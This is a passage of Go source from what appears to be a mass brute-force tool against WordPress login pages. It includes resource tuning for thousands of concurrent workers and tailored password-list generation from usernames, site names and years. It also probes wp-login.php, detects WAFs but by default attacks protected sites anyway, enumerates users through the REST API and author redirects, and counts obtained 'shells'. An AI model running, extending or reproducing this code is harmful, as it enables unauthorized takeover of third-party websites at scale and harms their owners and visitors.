	}
	return 0
}

func parseCgroupLimit(s string) (int64, bool) {
	s = strings.TrimSpace(s)
	if s == "" || s == "max" {
		return 0, false
	}
	v, err := strconv.ParseInt(s, 10, 64)
	if err != nil || v <= 0 || v >= 1<<60 { // "no limit" sentinels
		return 0, false
	}
	return v, true
}

// cgroupMemoryUsage returns the REAL memory charged to this cgroup, in bytes.
// Unlike Go's MemStats, this includes kernel memory: TCP socket buffers,
// page cache, slab, and mmap'd regions. With hundreds of fasthttp connections
// those socket buffers alone can be 100-200 MB that Go never sees.
// Returns 0 if unavailable (non-Linux or bare-metal without cgroups).
func cgroupMemoryUsage() int64 {
	// Try the process's own cgroup path first (bare-metal VPS).
	if cgPath := selfCgroupPath(); cgPath != "" {
		if b, err := os.ReadFile("/sys/fs/cgroup" + cgPath + "/memory.current"); err == nil {
			v, err := strconv.ParseInt(strings.TrimSpace(string(b)), 10, 64)
			if err == nil && v > 0 {
				return v
			}
		}
	}
	// Root cgroup paths (Docker, LXC).
	for _, path := range []string{
		"/sys/fs/cgroup/memory.current",               // cgroup v2
		"/sys/fs/cgroup/memory/memory.usage_in_bytes", // cgroup v1
	} {
		b, err := os.ReadFile(path)
		if err != nil {
			continue
		}
		v, err := strconv.ParseInt(strings.TrimSpace(string(b)), 10, 64)
		if err == nil && v > 0 {
			return v
		}
	}
	return 0
}

// selfCgroupPath returns the cgroup v2 path for this process by reading
// /proc/self/cgroup. Returns "" for root cgroup or if unavailable.
func selfCgroupPath() string {
	b, err := os.ReadFile("/proc/self/cgroup")
	if err != nil {
		return ""
	}
	for _, line := range strings.Split(string(b), "\n") {
		// cgroup v2 format: "0::/<path>"
		parts := strings.SplitN(line, ":", 3)
		if len(parts) == 3 && parts[0] == "0" && parts[1] == "" {
			p := strings.TrimSpace(parts[2])
			if p == "" || p == "/" {
				return ""
			}
			return p
		}
	}
	return ""
}

// processRSS reads the resident set size from /proc/self/statm as a fallback
// when cgroup stats are unavailable (bare-metal VPS, etc.).
func processRSS() int64 {
	b, err := os.ReadFile("/proc/self/statm")
	if err != nil {
		return 0
	}
	fields := strings.Fields(string(b))
	if len(fields) < 2 {
		return 0
	}
	pages, err := strconv.ParseInt(fields[1], 10, 64)
	if err != nil {
		return 0
	}
	return pages * int64(os.Getpagesize())
}

// lowerOOMScore tries to make this process less attractive to the OOM killer.
// Requires root or CAP_SYS_RESOURCE. Fails silently if unprivileged.
func lowerOOMScore() {
	for _, score := range []string{"-500", "-200"} {
		if os.WriteFile("/proc/self/oom_score_adj", []byte(score), 0o200) == nil {
			if *verbose {
				logPrintf("oom_score_adj set to %s\n", score)
			}
			return
		}
	}
}

// memoryWatchdog is a fast-cycle safety net (1 s) separate from the adjuster
// (3 s). If cgroup usage spikes between adjuster ticks the watchdog catches
// it before the OOM killer does.
func memoryWatchdog() {
	if cgroupLimit <= 0 {
		return // no ceiling to defend against
	}
	t := time.NewTicker(time.Second)
	defer t.Stop()
	for {
		select {
		case <-workerStop:
			return
		case <-t.C:
			used := cgroupMemoryUsage()
			if used <= 0 {
				continue
			}
			ratio := float64(used) / float64(cgroupLimit)
			if ratio > 0.90 {
				targetWorkers.Store(int64(*minWorkers))
				runtime.GC()
				debug.FreeOSMemory()
				logPrintf("[WATCHDOG] %.0f%% cgroup usage (%dMB/%dMB) — emergency GC\n",
					ratio*100, used>>20, cgroupLimit>>20)
			} else if ratio > 0.80 {
				debug.FreeOSMemory()
			}
		}
	}
}

// ============================================================================
// CHECKPOINT / RESUME
// ============================================================================

// loadProgress reads the checkpoint file and returns the recorded outcome per
// site. Rows are "site<TAB>status"; bare rows from older versions count as
// finished.
type progressEntry struct {
	status string
	offset int
}

func loadProgress(path string) map[string]progressEntry {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil
	}
	done := make(map[string]progressEntry)
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		parts := strings.Split(line, "\t")
		site := parts[0]
		e := progressEntry{status: "done"}
		if len(parts) > 1 {
			e.status = parts[1]
		}
		if len(parts) > 2 {
			if n, err := strconv.Atoi(parts[2]); err == nil && n > 0 {
				e.offset = n
			}
		}
		// Keyed without the scheme: the prober may record the http:// fallback
		// while the list holds https://, and an exact match would then miss and
		// reprocess the whole site on every phase.
		done[progressKey(site)] = e
	}
	return done
}

// progressKey is the resume identity of a site: host+path, lowercased, without
// scheme or trailing slash. The scheme is decided per run by the probe, so it
// must not take part in matching.
func progressKey(site string) string {
	s := strings.ToLower(strings.TrimSpace(site))
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	return strings.TrimRight(s, "/")
}

// statusPath honours -status; the default sits beside the progress ledger.
func statusPath(progressPath string) string {
	if *statusFile != "" {
		return *statusFile
	}
	return filepath.Join(filepath.Dir(progressPath), "status.txt")
}

// writeStatusSnapshot renders the done/total marker from the current list and
// ledger. Definitive outcomes count as done; retryable rows do not. It is
// written atomically so a reader never sees half a file.
func writeStatusSnapshot(sitesPath, progressPath, state string) {
	sp := statusPath(progressPath)
	target := make(map[string]struct{}, 4096)
	if f, err := os.Open(sitesPath); err == nil {
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 1<<16), 1<<20)
		for sc.Scan() {
			line := strings.TrimSpace(sc.Text())
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			target[progressKey(normalizeSite(line))] = struct{}{}
		}
		f.Close()
	}
	finished := make(map[string]bool, len(target))
	if f, err := os.Open(progressPath); err == nil {
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 1<<16), 1<<20)
		for sc.Scan() {
			parts := strings.SplitN(sc.Text(), "\t", 3)
			k := progressKey(parts[0])
			if _, ok := target[k]; !ok {
				continue
			}
			st := "done"
			if len(parts) > 1 {
				st = parts[1]
			}
			finished[k] = !retryableStatus(st)
		}
		f.Close()
	}
	done := 0
	for _, ok := range finished {
		if ok {
			done++
		}
	}
	total := len(target)
	pct := 0.0
	if total > 0 {
		pct = float64(done) * 100 / float64(total)
	}
	shells := 0
	if data, err := os.ReadFile(filepath.Join(appDir(), "shells.txt")); err == nil {
		shells = strings.Count(string(data), "\n")
	}
	var b strings.Builder
	reqs, atts, ers := stats.requests.Load(), stats.attempts.Load(), stats.errors.Load()
	avg := int64(0)
	if n := stats.statusN.Swap(0); n > 0 {
		avg = stats.statusSum.Swap(0) / n
	}
	fmt.Fprintf(&b, "state=%s\ndone=%d\ntotal=%d\nremaining=%d\npct=%.1f\nphase=%d\nworkers=%d\nshells=%d\nrequests=%d\nattempts=%d\nerrors=%d\navg_ms=%d\nload=%.2f\npid=%d\nupdated=%s\n",
		state, done, total, max(total-done, 0), pct, *maxAttempts, targetWorkers.Load(), shells, reqs, atts, ers, avg, loadAverage1(), os.Getpid(), time.Now().Format(time.RFC3339))
	os.MkdirAll(filepath.Dir(sp), 0o755)
	tmp := sp + ".tmp"
	if err := os.WriteFile(tmp, []byte(b.String()), 0o644); err == nil {
		os.Rename(tmp, sp)
	}
}

// startStatusWriter refreshes the marker every 10 s and returns a stop func
// that writes one final snapshot with the given state.
func startStatusWriter() func(string) {
	stop := make(chan struct{})
	done := make(chan struct{})
	go func() {
		defer close(done)
		writeStatusSnapshot(*sitesFile, *progressFile, "running")
		t := time.NewTicker(10 * time.Second)
		defer t.Stop()
		for {
			select {
			case <-stop:
				return
			case <-t.C:
				writeStatusSnapshot(*sitesFile, *progressFile, "running")
			}
		}
	}()
	return func(state string) {
		close(stop)
		<-done
		writeStatusSnapshot(*sitesFile, *progressFile, state)
	}
}

// removeDone clears the finished marker for a fresh run.
func removeDone() {
	os.Remove(filepath.Join(filepath.Dir(*progressFile), "done"))
}

// retryableStatus reports whether a recorded outcome deserves another run.
// Definitive endings stay finished; infrastructure failures are requeued.
func retryableStatus(status string) bool {
	if !*retryFailed {
		return false
	}
	switch status {
	case "", "done", "verified_success", "not_wordpress", "candidates_exhausted":
		return false
	case "cancelled", "network_error", "slow", "blocked", "rate_limited", "unavailable", "attempt_limit":
		return true
	}
	return strings.HasPrefix(status, "waf_")
}

// markDone appends a completed site URL and its outcome to the checkpoint file
// and fsyncs immediately. fsync is the key: the kernel flushes the write to
// disk before we continue, so even a SIGKILL (OOM) right after this call can't
// lose it.
func markDone(site, status string, offset int) {
	if status == "" {
		status = "done"
	}
	progressMu.Lock()
	defer progressMu.Unlock()
	if progressOut != nil {
		if offset > 0 {
			fmt.Fprintf(progressOut, "%s\t%s\t%d\n", site, status, offset)
		} else {
			progressOut.WriteString(site + "\t" + status + "\n")
		}
		progressOut.Sync()
	}
}

// ============================================================================
// TURBO MODE - MAXIMIZE RESOURCE USAGE
// ============================================================================

// autoTune detects system resources and scales defaults for maximum throughput.
// Only overrides flags the user didn't explicitly set.
func autoTune() {
	cpus := runtime.NumCPU()
	totalMB := getTotalRAM()
	if totalMB <= 0 {
		totalMB = 1024
	}

	raiseFDLimit()
	tuneKernel()

	// Scale workers: ~1000 per GB of RAM (was 500), capped by CPU.
	// More aggressive for resource exhaustion
	ramWorkers := int(totalMB) / 1024 * 1000
	cpuWorkers := cpus * 350 // 4 vCPU boxes start at 1400; latency guard trims further
	workers := min(ramWorkers, cpuWorkers)
	workers = max(workers, 250)   // was 200
	workers = min(workers, 15000) // was 10000

	// When the operator capped workers explicitly, derive the other knobs
	// from that cap instead of the RAM figure, so -max-workers actually wins.
	if flagSet("max-workers") && *maxWorkers > 0 {
		workers = *maxWorkers
	}
	if !flagSet("max-workers") {
		*maxWorkers = workers
	}
	if !flagSet("min-workers") {
		*minWorkers = max(workers/5, 50)
	}
	if *minWorkers > workers {
		*minWorkers = workers
	}
	if !flagSet("max-active-sites") {
		// Allow more concurrent sites (was workers/10, now workers/5)
		*maxActive = min(max(workers/5, 30), 1000) // was 500
	}

	// GC: trade memory for throughput — collect less often.
	// The memory limit still caps total usage.
	debug.SetGCPercent(300) // was 200 - collect even less frequently

	logPrintf("auto: %d CPUs, %d MB RAM → %d workers (%d-%d), %d active sites\n",
		cpus, totalMB, workers, *minWorkers, *maxWorkers, *maxActive)
}

func turboQueueSize() int {
	// Deep enough to bridge a timeout (workers*timeout), not deeper: every
	// queued attempt for a site that cracked or got blocked is dead weight
	// until a worker dequeues it. 16x workers produced ~9x more dequeues than
	// real requests in testing.
	return max(*maxWorkers*8, 4096)
}

func flagSet(name string) bool {
	set := false
	flag.Visit(func(f *flag.Flag) {
		if f.Name == name {
			set = true
		}
	})
	return set
}

// getTotalRAM returns system RAM in megabytes via /proc/meminfo.
func getTotalRAM() int64 {
	b, err := os.ReadFile("/proc/meminfo")
	if err != nil {
		return 0
	}
	for _, line := range strings.Split(string(b), "\n") {
		if strings.HasPrefix(line, "MemTotal:") {
			fields := strings.Fields(line)
			if len(fields) >= 2 {
				kb, _ := strconv.ParseInt(fields[1], 10, 64)
				return kb / 1024
			}
		}
	}
	return 0
}

// raiseFDLimit bumps the file descriptor soft limit to the hard limit.
// Each TCP connection consumes one fd. Thousands of workers = thousands of fds.
func raiseFDLimit() {
	var rLimit syscall.Rlimit
	if err := syscall.Getrlimit(syscall.RLIMIT_NOFILE, &rLimit); err != nil {
		return
	}
	if rLimit.Cur >= rLimit.Max {
		return
	}
	old := rLimit.Cur
	rLimit.Cur = rLimit.Max
	if syscall.Setrlimit(syscall.RLIMIT_NOFILE, &rLimit) == nil && *verbose {
		logPrintf("fd limit %d → %d\n", old, rLimit.Cur)
	}
}

// tuneKernel applies sysctl settings for max outbound TCP throughput.
// Requires root. Fails silently otherwise.
func tuneKernel() {
	if runtime.GOOS != "linux" {
		return
	}
	settings := [][2]string{
		{"net/ipv4/ip_local_port_range", "1024 65535"},
		{"net/ipv4/tcp_tw_reuse", "1"},
		{"net/ipv4/tcp_fin_timeout", "15"},
		{"net/core/rmem_max", "16777216"},
		{"net/core/wmem_max", "16777216"},
		{"net/ipv4/tcp_rmem", "4096 87380 16777216"},
		{"net/ipv4/tcp_wmem", "4096 65536 16777216"},
		{"fs/file-max", "1048576"},
	}
	applied := 0
	for _, s := range settings {
		if os.WriteFile("/proc/sys/"+s[0], []byte(s[1]), 0o644) == nil {
			applied++
		}
	}
	if applied > 0 && *verbose {
		logPrintf("kernel: applied %d/%d tunings\n", applied, len(settings))
	}
}

// ── DNS cache ───────────────────────────────────────────────────────────
// Avoids repeated DNS lookups when establishing new connections to the same
// hosts. At thousands of concurrent connections this removes a real bottleneck.

type dnsCacheEntry struct {
	ips     []string
	expires time.Time
}

var dnsLookupCache sync.Map

// dialTimeout caps the connect phase. Dead harvested hosts burn the full
// request timeout on SYN; 3 s frees the worker for a live target instead.
const dialTimeout = 2 * time.Second

func cachedDial(addr string) (net.Conn, error) {
	host, port, err := net.SplitHostPort(addr)
	if err != nil {
		return fasthttp.DialTimeout(addr, dialTimeout)
	}

	// A cached address that stopped accepting connections must not poison the
	// host for the whole TTL: try it, then re-resolve rather than failing.
	if entry, ok := dnsLookupCache.Load(host); ok {
		e := entry.(*dnsCacheEntry)
		if time.Now().Before(e.expires) && len(e.ips) > 0 {
			if conn, dialErr := fasthttp.DialTimeout(e.ips[0]+":"+port, dialTimeout); dialErr == nil {
				return conn, nil
			}
		}
		dnsLookupCache.Delete(host)
	}

	ips, lookupErr := net.LookupHost(host)
	if lookupErr != nil || len(ips) == 0 {
		return fasthttp.DialTimeout(addr, dialTimeout) // let the resolver/timeout decide
	}

	for i, ip := range ips {
		timeout := dialTimeout
		if i > 0 {
			timeout = 1500 * time.Millisecond
		}
		conn, dialErr := fasthttp.DialTimeout(ip+":"+port, timeout)
		if dialErr == nil {
			dnsLookupCache.Store(host, &dnsCacheEntry{
				ips:     ips,
				expires: time.Now().Add(5 * time.Minute),
			})
			return conn, nil
		}
	}

	// Last chance: the hostname may resolve through a different path than
	// net.LookupHost reported (rare, e.g. NSS plugins).
	return fasthttp.DialTimeout(addr, dialTimeout)
}

// ============================================================================
// SMART PASSWORD GENERATION
// ============================================================================

func generateSitePasswords(basePasswords []string, site string, users []string) []string {
	siteName, domainName := extractSiteInfo(site)

	var tier1 []string
	var others []string
	seen := make(map[string]bool)

	addTier1 := func(p string) {
		if p != "" && !seen[p] {
			seen[p] = true
			tier1 = append(tier1, p)
		}
	}
	addOther := func(p string) {
		if p != "" && !seen[p] && !strings.Contains(p, "[") {
			seen[p] = true
			others = append(others, p)
		}
	}

	// TIER 1: tried first, in order.
	for _, user := range users {
		addTier1(user)
		addTier1(strings.ToLower(user))
		addTier1(user + "123")
		addTier1(user + "!")
		addTier1(user + "1")
	}
	addTier1("pass")
	addTier1("password")
	addTier1("123456")
	addTier1(siteName)
	addTier1(domainName)
	addTier1(siteName + "123")
	addTier1(domainName + "123")

	year := fmt.Sprintf("%d", time.Now().Year())
	year2 := year[2:]
	prevYear := fmt.Sprintf("%d", time.Now().Year()-1)

	addTier1(siteName + year)
	addTier1(siteName + year2)
	addTier1(siteName + prevYear)
	addTier1(domainName + year)
	for _, user := range users {
		addTier1(user + year)
		addTier1(user + year2)
	}

	for _, p := range []string{"password1", "Password1", "admin123", "letmein", "welcome", "qwerty", "root", "test"} {
		addTier1(p)
	}

	// Everything else: generated variations + expanded wordlist templates.
	prevYear2 := prevYear[2:]
	for _, user := range users {
		for _, p := range generateSmartPasswords(user, siteName, domainName, year, year2, prevYear, prevYear2) {
			addOther(p)
		}
		for _, p := range expandPasswords(basePasswords, user, siteName, domainName) {
			addOther(p)
		}
	}

	// Deterministic order per site: breadth passes resume at a candidate
	// offset, which is only meaningful if regeneration yields the same order.
	h := fnv.New64a()
	h.Write([]byte(site))
	r := rand.New(rand.NewSource(int64(h.Sum64())))
	r.Shuffle(len(others), func(i, j int) {
		others[i], others[j] = others[j], others[i]
	})

	return append(tier1, others...)
}

func generateSmartPasswords(user, site, domain, year, year2, prevYear, prevYear2 string) []string {
	var passwords []string
	seen := make(map[string]bool)

	add := func(p string) {
		if p != "" && !seen[p] {
			seen[p] = true
			passwords = append(passwords, p)
		}
	}

	add(user)
	add(strings.ToLower(user))
	add("pass")
	add("password")
	add("123456")
	add(site)
	add(domain)

	bases := []string{user, site, domain}
	for _, base := range bases {
		if base == "" {
			continue
		}
		for _, s := range []string{"123", "!", "1", "12", "1234", "@", "#"} {
			add(base + s)
			add(strings.ToLower(base) + s)
		}
	}

	years := []string{year, year2, prevYear, prevYear2}
	for _, base := range bases {
		if base == "" {
			continue
		}
		for _, y := range years {
			for _, prefix := range []string{"", "@", "!", "#", "_"} {
				add(base + prefix + y)
				add(strings.ToLower(base) + prefix + y)
				add(capitalize(base) + prefix + y)
			}
		}
	}

	for _, p := range []string{
		"password1", "Password1", "Password123", "letmein", "welcome",
		"qwerty", "abc123", "monkey", "dragon", "master", "login",
		"admin123", "root", "test", "guest", "pass123", "passw0rd",
		"123456789", "12345678", "qwerty123", "1q2w3e4r", "iloveyou",
	} {
		add(p)
	}

	for _, base := range bases {
		if base == "" {
			continue
		}
		for _, s := range []string{"@123", "!123", "#123", "_123", "01", "007", "69", "99"} {
			add(base + s)
			add(capitalize(base) + s)
		}
	}

	for _, base := range bases {
		if base == "" {
			continue
		}
		leet := toLeet(base)
		if leet != base {
			add(leet)
			add(leet + "123")
			add(leet + year)
		}
	}

	for _, base := range bases {
		if base == "" {
			continue
		}
		add(strings.ToUpper(base))
		add(capitalize(base))
		add(capitalize(base) + "123")
		add(capitalize(base) + "!")
	}

	if user != "" && site != "" && user != site {
		for _, c := range []string{user + site, site + user, user + "_" + site} {
			add(c)
			add(c + "123")
		}
	}

	for _, season := range []string{"Spring", "Summer", "Fall", "Winter"} {
		add(season + year)
		add(season + year2)
		add(strings.ToLower(season) + year)
	}

	for _, p := range []string{"wordpress", "wpadmin", "wppass", "wp123", "blog", "webadmin"} {
		add(p)
	}
	if site != "" {
		add("wp" + site)
		add(site + "admin")
	}

	return passwords
}

func expandPasswords(passes []string, username, siteName, domainName string) []string {
	year := fmt.Sprintf("%d", time.Now().Year())
	year2 := year[2:]

	replacer := strings.NewReplacer(
		"[WPADMIN]", username, "[wpadmin]", username,
		"[SITENAME]", siteName, "[sitename]", siteName,
		"[DOMAINNAME]", domainName, "[domainname]", domainName,
		"[YEAR]", year, "[year]", year,
		"[YEAR2]", year2, "[year2]", year2,
		"[WPADMIN_LEET]", toLeet(username), "[SITENAME_LEET]", toLeet(siteName),
		"[WPADMIN_CAP]", capitalize(username), "[SITENAME_CAP]", capitalize(siteName),
	)

	var expanded []string
	seen := make(map[string]bool)
	for _, p := range passes {
		np := replacer.Replace(p)
		if np != "" && !seen[np] {
			seen[np] = true
			expanded = append(expanded, np)
		}
	}
	return expanded
}

// ============================================================================
// WAF & PRE-FLIGHT CHECK
// ============================================================================

// quickCheck classifies a site before we spend attempts on it.
// "" means clean; anything else is the skip reason.
// quickCheck classifies a site before we spend attempts on it and returns the
// session cookies of that very page for reuse by every login attempt.
func checkTimeout() time.Duration {
	t := *timeoutSec
	if t > 3 {
		t = 3 // a dead host must not cost the full request timeout
	}
	return time.Duration(t) * time.Second
}

type probeResult struct {
	site, reason, cookies string
}

// probe fetches the login page once and classifies it.
func probe(site string) probeResult {
	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(site + "/wp-login.php")
	req.Header.SetMethod("GET")
	req.Header.Set("User-Agent", randomUA())

	start := time.Now()
	err := httpClient.DoTimeout(req, resp, checkTimeout())
	elapsed := time.Since(start)
	stats.requests.Add(1)

	if err != nil {
		return probeResult{site, "network_error", ""}
	}
	if elapsed.Milliseconds() > int64(*slowThresh) {
		return probeResult{site, "slow", ""}
	}

	// 403 (Cloudflare / WAF challenge) and 429/503 are no longer terminal: the
	// site is attacked and only the block/slow counters in processAttempt end
	// it. 404 is the one answer that really means "no WordPress here".
	if resp.StatusCode() == fasthttp.StatusNotFound {
		return probeResult{site, "not_wordpress", ""}
	}
	if *skipWaf && resp.StatusCode() >= 400 {
		switch resp.StatusCode() {
		case fasthttp.StatusForbidden, fasthttp.StatusNotAcceptable:
			return probeResult{site, "blocked", ""}
		case fasthttp.StatusTooManyRequests:
			return probeResult{site, "rate_limited", ""}
		case fasthttp.StatusServiceUnavailable:
			return probeResult{site, "unavailable", ""}
		}
	}

	// A WAF signature alone no longer disqualifies a site: many WAFs inject it
	// into ordinary pages. Only a page without any login form is skipped, and
	// even then a challenge page is still attacked because the block counter
	// stops it soon enough if the form never becomes reachable.
	waf := ""
	if waf = detectWAF(resp.Body(), &resp.Header); waf != "" {
		if *skipWaf {
			return probeResult{site, "waf_" + waf, ""}
		}
		diagLog("WAF", site, "detected: "+waf+", attacking anyway")
	}
	if waf == "" && !isWordPressLogin(resp.Body()) {
		return probeResult{site, "not_wordpress", ""}
	}

	var cookies []string
	resp.Header.VisitAll(func(key, value []byte) {
		if strings.EqualFold(string(key), "Set-Cookie") {
			sv := string(value)
			if idx := strings.IndexByte(sv, ';'); idx > 0 {
				cookies = append(cookies, strings.TrimSpace(sv[:idx]))
			}
		}
	})
	return probeResult{site, "", strings.Join(cookies, "; ")}
}

// quickCheck classifies a site before we spend attempts on it and returns the
// session cookies of that very page for reuse by every login attempt. Both
// schemes are probed concurrently: dead hosts cost one timeout instead of
// three sequential ones, which dominates the pre-flight on a mostly-dead list.
// quickCheck classifies a site before we spend attempts on it. Only https is
// probed: no scheme fallback, an error means the site is dropped.
func quickCheck(site string) (string, string, string) {
	res := probe(site)
	if res.reason != "" {
		return site, res.reason, ""
	}
	return res.site, "", res.cookies
}

// quickCheckRetry keeps the old name; the retry is now the concurrent scheme
// probe inside quickCheck.
func quickCheckRetry(site string) (string, string, string) {
	return quickCheck(site)
}

// swapScheme flips https:// to http:// and vice versa.
func swapScheme(site string) string {
	switch {
	case strings.HasPrefix(site, "https://"):
		return "http://" + strings.TrimPrefix(site, "https://")
	case strings.HasPrefix(site, "http://"):
		return "https://" + strings.TrimPrefix(site, "http://")
	}
	return ""
}

func detectWAF(body []byte, headers *fasthttp.ResponseHeader) string {
	wafHeaders := map[string]string{
		"CF-RAY": "cloudflare", "CF-Cache-Status": "cloudflare",
		"X-Sucuri-ID": "sucuri", "X-Sucuri-Cache": "sucuri",
	}
	for header, wafName := range wafHeaders {
		if len(headers.Peek(header)) > 0 {
			return wafName
		}
	}
	if strings.EqualFold(string(headers.Peek("Server")), "cloudflare") {
		return "cloudflare"
	}

	lower := strings.ToLower(string(body[:min(len(body), 8192)]))

	if strings.Contains(lower, "one moment") && strings.Contains(lower, "window.location.reload") {
		return "cf_js_challenge"
	}

	wafSignatures := map[string]string{
		"challenge-platform": "cloudflare", "cf-browser-verification": "cloudflare",
		"wordfence": "wordfence", "wfwaf": "wordfence",
		"sucuri": "sucuri", "imunify360": "imunify",
		"captcha-delivery": "captcha", "mod_security": "modsec", "modsecurity": "modsec",
		"g-recaptcha": "recaptcha", "h-captcha": "hcaptcha", "cf-turnstile": "turnstile",
		"access denied": "waf", "request blocked": "waf",
		"verify you are human": "waf", "too many requests": "ratelimit", "firewall": "waf",
	}
	for sig, wafName := range wafSignatures {
		if strings.Contains(lower, sig) {
			return wafName
		}
	}
	return ""
}

func isWordPressLogin(body []byte) bool {
	lower := strings.ToLower(string(body))
	return strings.Contains(lower, "name=\"log\"") &&
		strings.Contains(lower, "name=\"pwd\"") &&
		(strings.Contains(lower, "wp-login") || strings.Contains(lower, "wordpress"))
}

// ============================================================================
// USER ENUMERATION
// ============================================================================

func enumerateUsers(site string) []string {
	var mu sync.Mutex
	seen := make(map[string]bool)
	var users []string

	// found is closed as soon as any source yields a user, which wakes every
	// remaining goroutine. Closing broadcasts; a buffered send would only wake
	// one receiver.
	found := make(chan struct{})
	var foundOnce sync.Once
	markFound := func() { foundOnce.Do(func() { close(found) }) }

	addUser := func(u string) bool {
		u = strings.TrimSpace(u)
		if u == "" || len(u) > 60 {
			return false
		}
		mu.Lock()
		defer mu.Unlock()
		if !seen[u] {
			seen[u] = true
			users = append(users, u)
			return true
		}
		return false
	}

	var wg sync.WaitGroup
	enumTimeout := time.Duration(max(1, *timeoutSec/2)) * time.Second // fast timeout for enum
	ctx, cancel := context.WithTimeout(context.Background(), enumTimeout)
	defer cancel()

	// REST API - parallel endpoints with fast timeout.
	// Both goroutines are tracked so wg.Wait() only returns after users stop
	// being appended.
	endpoints := []string{
		site + "/wp-json/wp/v2/users",
		site + "/index.php?rest_route=/wp/v2/users",
	}
	for _, endpoint := range endpoints {
		wg.Add(1)
		go func(url string) {
			defer wg.Done()
			select {
			case <-found:
				return
			case <-ctx.Done():
				return
			default:
			}

			req := fasthttp.AcquireRequest()
			resp := fasthttp.AcquireResponse()
			defer fasthttp.ReleaseRequest(req)
			defer fasthttp.ReleaseResponse(resp)

			req.SetRequestURI(url)
			req.Header.SetMethod("GET")
			req.Header.Set("User-Agent", randomUA())
			req.Header.Set("Accept", "application/json")

			err := httpClient.DoTimeout(req, resp, enumTimeout)
			stats.requests.Add(1)

			if err == nil && resp.StatusCode() == 200 {
				var restUsers []struct {
					Slug string `json:"slug"`
				}
				if json.Unmarshal(resp.Body(), &restUsers) == nil && len(restUsers) > 0 {
					for _, u := range restUsers {
						if addUser(u.Slug) {
							markFound()
						}
					}
				}
			}
		}(endpoint)
	}

	// Author archive redirects - all 5 in parallel
	for i := 1; i <= 5; i++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			select {
			case <-found:
				return
			case <-ctx.Done():
				return
			default:
			}

			req := fasthttp.AcquireRequest()
			resp := fasthttp.AcquireResponse()
			defer fasthttp.ReleaseRequest(req)
			defer fasthttp.ReleaseResponse(resp)

			req.SetRequestURI(fmt.Sprintf("%s/?author=%d", site, id))
			req.Header.SetMethod("HEAD")
			req.Header.Set("User-Agent", randomUA())

			err := httpClient.DoTimeout(req, resp, enumTimeout)
			stats.requests.Add(1)

			if err == nil {
				loc := string(resp.Header.Peek("Location"))
				if strings.Contains(loc, "/author/") {
					parts := strings.Split(loc, "/author/")
					if len(parts) > 1 && addUser(strings.Trim(parts[1], "/")) {
						markFound()
					}
				}
			}
		}(i)
	}

	wg.Wait()
	return users
}

// ============================================================================
// SCAN MODE
// ============================================================================

type scanResult struct {
	site    string
	status  string
	users   []string
	latency int64
}

func runScanMode(sites []string) {
	httpClient = newHTTPClient()
	fmt.Fprintf(os.Stderr, "scan mode: checking %d sites\n", len(sites))
	start := time.Now()

	workers := min(*maxWorkers, 300)
	workers = max(workers, 10)

	resCh := make(chan scanResult, len(sites))
	siteCh := make(chan string, 256)
	var wg sync.WaitGroup

	for i := 0; i < workers; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for site := range siteCh {
				resCh <- scanSite(site)
			}
		}()
	}
	for _, s := range sites {
		siteCh <- s
	}
	close(siteCh)
	go func() {
		wg.Wait()
		close(resCh)
	}()

	var clean, protected, notWP, noUsers, timeouts int
	var cleanSites []string

	for r := range resCh {
		switch r.status {
		case "ok":
			clean++
			cleanSites = append(cleanSites, r.site)
			if *verbose {
				fmt.Fprintf(os.Stderr, "✓ %s [%dms] users:%v\n", r.site, r.latency, r.users)
			}
		case "timeout", "network_error":
			timeouts++
			if *debugFlag {
				fmt.Fprintf(os.Stderr, "⏱ %s: %s\n", r.site, r.status)
			}
		case "not_wp":
			notWP++
			if *debugFlag {
				fmt.Fprintf(os.Stderr, "✗ %s: not wordpress\n", r.site)
			}
		case "no_users":
			noUsers++
			if *debugFlag {
				fmt.Fprintf(os.Stderr, "✗ %s: no users found\n", r.site)
			}
		default:
			protected++
			if *debugFlag {
				fmt.Fprintf(os.Stderr, "🛡 %s: %s\n", r.site, r.status)
			}
		}
	}

	if len(cleanSites) > 0 {
		if f, err := os.OpenFile(*scanOutput, os.O_CREATE|os.O_TRUNC|os.O_WRONLY, 0o600); err == nil {
			for _, s := range cleanSites {
				f.WriteString(s + "\n")
			}
			f.Close()
		}
	}

	elapsed := time.Since(start)
	fmt.Fprintf(os.Stderr, "\nscan complete in %v\n", elapsed.Round(time.Millisecond))
	fmt.Fprintf(os.Stderr, "  ✓ clean:      %d\n  🛡 protected: %d\n  ✗ not wp:     %d\n  👤 no users:  %d\n  ⏱ timeout:   %d\n",
		clean, protected, notWP, noUsers, timeouts)
	if len(cleanSites) > 0 {
		fmt.Fprintf(os.Stderr, "clean sites saved to %s\n", *scanOutput)
	}
	fmt.Printf("clean = %d/%d\n", clean, len(sites))
}

func scanSite(site string) scanResult {
	result := scanResult{site: site}

	req := fasthttp.AcquireRequest()
	resp := fasthttp.AcquireResponse()
	defer fasthttp.ReleaseRequest(req)
	defer fasthttp.ReleaseResponse(resp)

	req.SetRequestURI(site + "/wp-login.php")
	req.Header.SetMethod("GET")
	req.Header.Set("User-Agent", randomUA())

	start := time.Now()
	err := httpClient.DoTimeout(req, resp, time.Duration(*timeoutSec)*time.Second)
	result.latency = time.Since(start).Milliseconds()

	if err != nil {
		result.status = "timeout"
		return result
	}

	status := resp.StatusCode()
	switch {
	case status == fasthttp.StatusNotFound:
		result.status = "not_wp"
		return result
	case status == fasthttp.StatusForbidden || status == fasthttp.StatusNotAcceptable ||
		status == fasthttp.StatusTooManyRequests || status == fasthttp.StatusServiceUnavailable:
		result.status = "blocked"
		return result
	}

	if *skipWaf {
		if waf := detectWAF(resp.Body(), &resp.Header); waf != "" {
			result.status = waf
			return result
		}
	}

	if !isWordPressLogin(resp.Body()) {
		result.status = "not_wp"
		return result
	}

	users := enumerateUsers(site)
	if len(users) == 0 {
		result.status = "no_users"
		return result
	}

	result.status = "ok"
	result.users = users
	return result
}

// ============================================================================
// PROGRESS
// ============================================================================

func displayProgress(total int) {
